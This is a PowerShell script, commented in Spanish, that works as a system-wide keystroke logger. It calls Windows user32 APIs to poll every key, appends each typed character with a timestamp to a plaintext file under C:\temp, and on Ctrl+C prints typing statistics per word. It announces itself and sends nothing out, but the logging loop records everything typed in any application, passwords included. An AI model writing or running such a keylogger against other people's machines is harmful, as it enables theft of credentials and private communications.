# --- CONFIGURACIÓN ---
$path = "C:\temp\keycap_detailed.txt"
if ((Test-Path $path) -eq $false) { New-Item $path -Force }

# --- DEFINICIÓN DE LA API ---
$signatures = @'
[DllImport("user32.dll", CharSet=CharSet.Auto, ExactSpelling=true)]
public static extern short GetAsyncKeyState(int virtualKeyCode);
[DllImport("user32.dll", CharSet=CharSet.Auto)]
public static extern int GetKeyboardState(byte[] keystate);
[DllImport("user32.dll", CharSet=CharSet.Auto)]
public static extern int MapVirtualKey(uint uCode, int uMapType);
[DllImport("user32.dll", CharSet=CharSet.Auto)]
public static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpkeystate, System.Text.StringBuilder pwszBuff, int cchBuff, uint wFlags);
'@
$API = Add-Type -MemberDefinition $signatures -Name 'Win32' -Namespace API -PassThru

# --- FUNCIÓN DE ANÁLISIS ---
function Analyze-KeyLog {
    param([string]$filePath)
    
    if (-not (Test-Path $filePath)) { 
        Write-Host "Archivo no encontrado." -ForegroundColor Red
        return 
    }

    $lines = Get-Content $filePath
    $allChars = ""
    $timestamps = @()
    $punctuationCount = 0
    $lineCount = 0
    $punctuationRegex = '[!"#$%&''()*+,\-./:;<=>?@\[\\\]^_`{|}~]' # Símbolos estándar

    # 1. Procesar datos crudos
    foreach ($line in $lines) {
        $parts = $line.Split('|')
        if ($parts.Count -ge 2) {
            $ts = [datetime]$parts[0]
            $char = $parts[1]
            
            $timestamps += $ts
            $allChars += $char

            if ($char -eq "`n" -or $char -eq "`r") { $lineCount++ }
            
            if ($char -match $punctuationRegex) { $punctuationCount++ }
        }
    }

    # 2. Agrupar por palabras (cada vez que hay un espacio o salto de linea)
    $wordsStats = @()
    $currentWordChars = ""
    $wordStartTs = $timestamps[0]
    $wordIndex = 0

    for ($i = 0; $i -lt $timestamps.Count; $i++) {
        $char = $allChars[$i]
        
        if ($char -eq " " -or $char -eq "`n" -or $char -eq "`r") {
            if ($currentWordChars.Length -gt 0) {
                $wordsStats += [PSCustomObject]@{
                    Palabra      = $currentWordChars
                    Inicio       = $wordStartTs
                    Fin          = $timestamps[$i]
                    DuracionSec  = ($timestamps[$i] - $wordStartTs).TotalSeconds
                    Caracteres  = $currentWordChars.Length
                }
                $currentWordChars = ""
            }
            if ($timestamps.Count -gt $i + 1) { $wordStartTs = $timestamps[$i+1] }
        } else {
            $currentWordChars += $char
        }
    }

    # 3. Mostrar Resultados
    Write-Host "`n--- RESUMEN DE ACTIVIDAD ---" -ForegroundColor Cyan
    Write-Host "Total Caracteres: $($allChars.Length)"
    Write-Host "Total Puntuación: $punctuationCount"
    Write-Host "Total Lineas:     $lineCount"
    Write-Host "Total Palabras:    $($wordsStats.Count)"
    Write-Host "----------------------------`n"

    if ($wordsStats.Count -gt 0) {
        Write-Host "DETALLE POR PALABRA:" -ForegroundColor Yellow
        $wordsStats | Format-Table -AutoSize
    }
}

# --- LOOP PRINCIPAL (LOGGER) ---
Write-Host "Iniciando registro... (Presiona Ctrl+C para detener y ver análisis)" -ForegroundColor Green

try {
    while ($true) {
        Start-Sleep -Milliseconds 40
        for ($ascii = 8; $ascii -le 254; $ascii++) { # Empezamos en 8 para capturar Enter (13)
            $state = $API::GetAsyncKeyState($ascii)
            
            if ($state -eq -32767) {
                $virtualKey = $API::MapVirtualKey($ascii, 3)
                $kbstate = New-Object -TypeName Byte[] -ArgumentList 256
                $API::GetKeyboardState($kbstate) | Out-Null
                $mychar = New-Object -TypeName System.Text.StringBuilder
                $success = $API::ToUnicode($ascii, $virtualKey, $kbstate, $mychar, $mychar.Capacity, 0)

                if ($success -gt 0) {
                    $char = $mychar.ToString()
                    $ts = Get-Date -Format "yyyy-MM-dd HH:mm:ss.fff"
                    [System.IO.File]::AppendAllText($path, "$ts|$char`n", [System.Text.Encoding]::UTF8)
                }
            }
        }
    }
} 
catch {
    # Al presionar Ctrl+C, el script sale del loop y ejecuta el análisis
    Write-Host "`nDetenido por el usuario." -ForegroundColor Yellow
    Analyze-KeyLog -filePath $path
}
finally {
    # Opcional: El análisis se ejecute siempre al cerrar
    # Analyze-KeyLog -filePath $path
}
